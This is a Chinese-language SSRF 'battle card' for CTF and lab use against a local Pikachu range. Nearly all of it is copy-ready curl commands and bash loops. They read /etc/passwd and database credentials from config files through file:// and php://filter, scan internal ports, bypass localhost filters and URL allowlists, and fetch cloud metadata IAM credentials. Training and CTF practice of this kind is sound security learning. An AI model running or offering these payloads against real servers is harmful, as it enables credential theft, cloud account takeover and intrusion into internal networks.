# SSRF 实战卡

> 一句话：**你给一个网址，服务器替你去请求，再把结果给你看。**
> 关键：`127.0.0.1` 是**服务器自己**，你从外面进不去，但它进得去。

---

# 1 三十秒判断

## 1.1 三个信号（中一个就是）

| 信号 | 例子 |
|---|---|
| 参数名像「地址」 | `?url=` `?uri=` `?link=` `?src=` `?target=` `?site=` `?domain=` `?host=` |
| 参数名像「文件」 | `?file=` `?path=` `?filename=` `?image=` `?img=` `?load=` |
| 页面功能是抓取/预览/代理/翻译 | 远程图片加载、网页预览、在线翻译、RSS、获取网页标题 |

## 1.2 反面对照（不是 SSRF）

| 现象 | 实际是什么 | 去哪张卡 |
|---|---|---|
| `?id=1` 显示文章内容 | SQL 注入 / 越权 | SQL 注入卡 / 越权卡 |
| `?file=about.php` 显示页面 | 文件包含 | 文件包含卡 |
| `?path=doc` 列出目录文件 | 目录遍历 | 改参数四连卡 |
| `?file=xxx.zip` 直接下载 | 不安全文件下载 | 改参数四连卡 |

**区分口诀**：**填的是「网址/协议」→ SSRF；填的是「文件名」→ 文件类漏洞。**

## 1.3 一步验证

在参数值里塞 `/etc/passwd`：

```bash
curl -s --noproxy '*' "http://目标/?url=/etc/passwd" | grep 'root:x:0:0'
```

| 结果 | 含义 |
|---|---|
| 出现 `root:x:0:0` | ✅ **洞成立，直接去第 3 节** |
| 空白 | 试 `file:///etc/passwd`（三个斜杠） |
| 报错 / 提示不允许 | 有过滤 → 第 4.3 节变形 |

---

# 2 三板斧

## 2.1 第一斧：`file://` 读本地文件（最快拿 flag）

```bash
# 不带协议（有的站能自动补）
curl -s --noproxy '*' "http://目标/?url=/etc/passwd" | grep 'root:x:0:0'

# 带协议（更稳，注意三个斜杠）
curl -s --noproxy '*' "http://目标/?url=file:///etc/passwd" | grep 'root:x:0:0'
```

> `file:///` = 协议 + 空主机 + 绝对路径。写 `file://etc/passwd` 是**错的**。

## 2.2 第二斧：`http://` 打内网

```bash
# 打服务器自己的 80 端口
curl -s --noproxy '*' "http://目标/?url=http://127.0.0.1/"

# 打内网里的某个路径
curl -s --noproxy '*' "http://目标/?url=http://127.0.0.1/admin/"
```

**能拿回内容 = 证明服务器替你访问了内网。**

## 2.3 第三斧：读 PHP 源码

```bash
curl -s --noproxy '*' "http://目标/?url=php://filter/convert.base64-encode/resource=/var/www/html/index.php" \
  | grep -oE '[A-Za-z0-9+/=]{60,}' | head -1 | base64 -d
```

> **注意**：`file_get_contents` 支持 `php://filter`，**不受文件包含那种「前缀」限制**，这是 SSRF 比 LFI 好用的地方。
> 输出是 base64，**必须 `base64 -d` 解码**。

---

# 3 拿 flag（先做这一步）

## 3.1 循环扫 14 个常见路径

```bash
T="http://目标"; P="url"

for F in /flag /flag.txt /flag.php /f1ag /flag1 /flag_is_here \
         /root/flag /tmp/flag /home/*/flag /var/www/html/flag.txt \
         /var/www/html/flag.php /app/flag.txt /flag_$(whoami) /etc/flag; do
  R=$(curl -s --noproxy '*' "$T?$P=$F" | grep -oE 'flag\{[^}]{1,120}\}' | head -1)
  [ -n "$R" ] && echo "✅ $F → $R"
done
```

**出 `flag{...}` 就复制提交。**

## 3.2 如果 flag 权限是 root（读不到）

先读 `/etc/passwd` 敲家目录，再读：

```bash
curl -s --noproxy '*' "$T?$P=/etc/passwd" | grep -E 'bash|sh$'
```

看到 `/home/xxx` 就去试 `/home/xxx/flag`。

## 3.3 如果 flag 在数据库里

先读配置文件找库密码：

```bash
for F in /var/www/html/config.php /var/www/html/db.php /var/www/html/conn.php \
         /app/config.php /app/database.php /var/www/html/include/config.php; do
  echo "=== $F ==="
  curl -s --noproxy '*' "$T?$P=php://filter/convert.base64-encode/resource=$F" \
    | grep -oE '[A-Za-z0-9+/=]{40,}' | head -1 | base64 -d | grep -iE 'pass|user|db|host' | head -5
done
```

拿到库密码后如果服务器上还有 phpMyAdmin，可以直接 `?url=http://127.0.0.1/phpmyadmin/` 打进去。

---

# 4 特殊情况

## 4.1 无回显（页面只显示「提交成功」）

**先判断到底有没有回显**：

```bash
# 打一个不存在的端口，看页面有没有 curl 报错信息
curl -s --noproxy '*' "$T?$P=http://127.0.0.1:1/" | head -20
```

| 结果 | 说明 |
|---|---|
| 页面有 `Connection refused` 之类文字 | **有回显**，只是内容空 → 继续换路径 |
| 页面完全没变化 | **真无回显** → 只能做端口探测（靠时间差） |

真无回显时的唯一可用招：

```bash
# 时间差探端口：开着的端口更快返回
for P in 22 80 3306 6379 8080; do
  echo -n "端口 $P → "
  curl -s -o /dev/null -w "%{time_total}s\n" "$T?$P=http://127.0.0.1:$P/"
done
```

**时间差 < 1 秒 = 端口开；> 3 秒 = 端口关或过滤。**

## 4.2 参数名不叫 url

**先看地址栏**：

| 你看到的 | 就用什么 |
|---|---|
| `?url=` `?uri=` `?link=` | `url` / `uri` / `link` |
| `?file=` `?path=` `?filename=` | `file` / `path` |
| `?src=` `?source=` `?image=` | `src` / `image` |
| `?target=` `?site=` `?domain=` | `target` / `site` |

**全部试一遍也只要 30 秒**：

```bash
for P in url uri link src source target site domain host file path filename image img load; do
  R=$(curl -s --noproxy '*' "$T?$P=/etc/passwd" | grep -c 'root:x:0:0')
  [ "$R" -gt 0 ] && echo "✅ 参数名是: $P"
done
```

## 4.3 `127.0.0.1` 被过滤（八种变形）

```bash
for U in 127.0.0.1 127.1 0.0.0.0 0 localhost \
         2130706433 0x7f000001 '[::1]' '[::ffff:127.0.0.1]'; do
  C=$(curl -s --noproxy '*' "$T?$P=http://$U/" | wc -c)
  echo "$C 字节 ← $U"
done
```

| 写法 | 原理 |
|---|---|
| `127.1` | 省略后三段，等价 127.0.0.1 |
| `0.0.0.0` / `0` | 本机所有地址 |
| `localhost` | 域名解析 |
| `2130706433` | 127.0.0.1 的十进制整数 |
| `0x7f000001` | 十六进制 |
| `[::1]` | IPv6 本机 |
| `[::ffff:127.0.0.1]` | IPv4-mapped IPv6 |

**字节数最大的那个 = 通的。**

## 4.4 只允许 http 协议

如果 `file://` 被拦，改用 `http://` 打本地服务，再靠服务端漏洞读文件：

```bash
# 打自己的 web 服务，读页面里的敏感信息
curl -s --noproxy '*' "$T?$P=http://127.0.0.1/"

# 打 6379 (Redis) / 3306 (MySQL) / 22 (SSH) 看 banner
curl -s --noproxy '*' "$T?$P=http://127.0.0.1:6379/"
```

## 4.5 URL 白名单绕过

如果提示「只允许访问 example.com」：

```bash
# ① 用 @ 混淆（解析器取 @ 后面的真实主机）
?url=http://example.com@127.0.0.1/

# ② 用 # 截断
?url=http://127.0.0.1/#example.com

# ③ 子域名方式（若有可控域名）
?url=http://127.0.0.1.example.com/

# ④ 用重定向（先让 example.com 跳到 127.0.0.1）
?url=http://example.com/redirect?to=http://127.0.0.1/
```

## 4.6 云服务器上的大杀器

```bash
# 阿里云
?url=http://100.100.100.200/latest/meta-data/

# AWS / 腾讯云 / 华为云
?url=http://169.254.169.254/latest/meta-data/
?url=http://169.254.169.254/latest/meta-data/iam/security-credentials/
```

**拿到的是临时 AK/SK** —— CTF 里通常只要求证明能读到这段文字。

---

# 5 报错速查

| 你看到 | 含义 | 下一步 |
|---|---|---|
| `root:x:0:0` | ✅ 洞成立 | 换 flag 路径 |
| `flag{...}` | ✅ **拿到** | 复制提交 |
| 页面完全空白 | 文件不存在 / 请求失败 | 换路径、换协议 |
| `failed to open stream` | 路径错 | 换 `/flag` `/flag.txt` |
| `Connection refused` | 端口关 | 换端口 |
| `Operation timed out` | 端口开但无响应 | 记下（可能是 SSH/Redis） |
| `不允许访问内网` / `forbidden` | 有过滤 | 4.3 八种变形 |
| `只允许访问 xxx.com` | 白名单 | 4.5 五招绕过 |
| `curl_exec() expects parameter` | URL 格式错 | 检查有没有写全协议 |
| 返回 base64 长串 | ✅ 走的是 filter | `base64 -d` 解码 |

---

# 6 靶场坐标（本机 pikachu）

| 页面 | 参数 | 能力 |
|---|---|---|
| `/vul/ssrf/ssrf_fgc.php` | GET `file` | `file_get_contents` → 读文件 / 读内网 / filter |
| `/vul/ssrf/ssrf_curl.php` | GET `url` | `curl_exec` → 任意协议 |
| `/vul/ssrf/ssrf_info/info1.php`<br>`/vul/ssrf/ssrf_info/info2.php` | — | 模拟内网资产 |
| `/vul/ssrf/flag.txt` | — | 摆设（web 直接能开） |
| **`/flag_rce.txt` 等** | — | **真目标**（web 根外） |

## 本机实测结果

```bash
B="http://localhost:8888/vul/ssrf"

# ① 读 passwd
curl -s "$B/ssrf_fgc.php?file=/etc/passwd" | grep -c 'root:x:0:0'
# → 1

# ② 读 flag（fgc）
curl -s "$B/ssrf_fgc.php?file=/flag_rce.txt" | grep -oE 'flag\{[^}]*\}'
# → flag{rce_exec_ping_2026}

# ③ 读 flag（curl 型）
curl -s "$B/ssrf_curl.php?url=file:///flag_rce.txt" | grep -oE 'flag\{[^}]*\}'
# → flag{rce_exec_ping_2026}

# ④ 打内网
curl -s "$B/ssrf_curl.php?url=http://127.0.0.1:8888/vul/ssrf/ssrf_info/info1.php" | grep '<title>'
# → <title>Get the pikachu</title>

# ⑤ 读源码（注意：容器里必须用 /app 路径，/var/www/html 是软链接）
curl -s "$B/ssrf_fgc.php?file=php://filter/convert.base64-encode/resource=/app/vul/ssrf/ssrf_fgc.php" \
  | grep -oE '^[A-Za-z0-9+/=]{60,}' | head -1 | base64 -d | head -3
# → <?php
```

---

# 7 口诀

```
参数填网址  →  /etc/passwd 验
file:///flag  →  拿到
http://127.0.0.1:端口  →  打内网
php://filter  →  读源码（记得 base64 -d）
被拦  →  127.1 / 0 / 2130706433 / [::1] / 0x7f000001
白名单  →  @ / # / 子域名 / 重定向
云上  →  100.100.100.200   169.254.169.254
```

## 8 分钟铁律

| 分钟 | 动作 |
|---|---|
| 0-1 | 认参数名 + `/etc/passwd` 验证 |
| 1-3 | 扫 14 个 flag 路径 |
| 3-5 | 没出 → `php://filter` 读 config/index 源码 |
| 5-6 | 被拦 → 试 8 种变形 |
| 6-7 | 打内网端口 / 云元数据 |
| 7-8 | 读源码找线索 |
| **8** | **换题** |

---

# 8 复制区

## 8.1 改这两个变量就开跑

```bash
T="http://目标"
P="url"
```

## 8.2 验证洞

```bash
curl -s --noproxy '*' "$T?$P=/etc/passwd" | grep -q 'root:x:0:0' \
  && echo "✅ SSRF 成立" || echo "❌ 试 file:///etc/passwd"
```

## 8.3 扫 flag

```bash
for F in /flag /flag.txt /flag.php /f1ag /flag1 /flag_is_here \
         /root/flag /tmp/flag /home/*/flag /var/www/html/flag.txt \
         /var/www/html/flag.php /app/flag.txt; do
  R=$(curl -s --noproxy '*' "$T?$P=$F" | grep -oE 'flag\{[^}]{1,120}\}' | head -1)
  [ -n "$R" ] && echo "✅ $F → $R"
done
```

## 8.4 读源码

```bash
for F in /var/www/html/config.php /var/www/html/index.php /var/www/html/db.php \
         /app/config.php /app/index.php; do
  echo "=== $F ==="
  curl -s --noproxy '*' "$T?$P=php://filter/convert.base64-encode/resource=$F" \
    | grep -oE '[A-Za-z0-9+/=]{40,}' | head -1 | base64 -d 2>/dev/null | head -15
done
```

## 8.5 试参数名

```bash
for Q in url uri link src source target site domain host file path filename image; do
  R=$(curl -s --noproxy '*' "$T?$Q=/etc/passwd" | grep -c 'root:x:0:0')
  [ "$R" -gt 0 ] && echo "✅ 参数名是: $Q"
done
```

## 8.6 变形

```bash
for U in 127.0.0.1 127.1 0.0.0.0 0 localhost 2130706433 0x7f000001 '[::1]'; do
  C=$(curl -s --noproxy '*' "$T?$P=http://$U/" | wc -c)
  echo "$C 字节 ← $U"
done
```

---

# 9 常见坑

| 坑 | 说明 |
|---|---|
| `file://etc/passwd` | ❌ 少一个斜杠，必须 `file:///` |
| 不打 `--noproxy '*'` | 本地 Clash 会劫持 → 打不到靶场 |
| filter 输入 `/var/www/html` 拿不到内容 | 容器里那是软链接，改 `/app` |
| filter 输出一大串乱码 | **是 base64**，要 `base64 -d` |
| 拿 `flag.txt` 当目标 | 模块目录里的 `flag.txt` 往往是摆设，真目标在 web 根外 |
| 端口探测看字节数 | 本靶场页面 HTML 占主导，**看不出差异**，改看时间差 |
| 用 `?id=` 打 SSRF | 参数名错了，先试 8.5 |
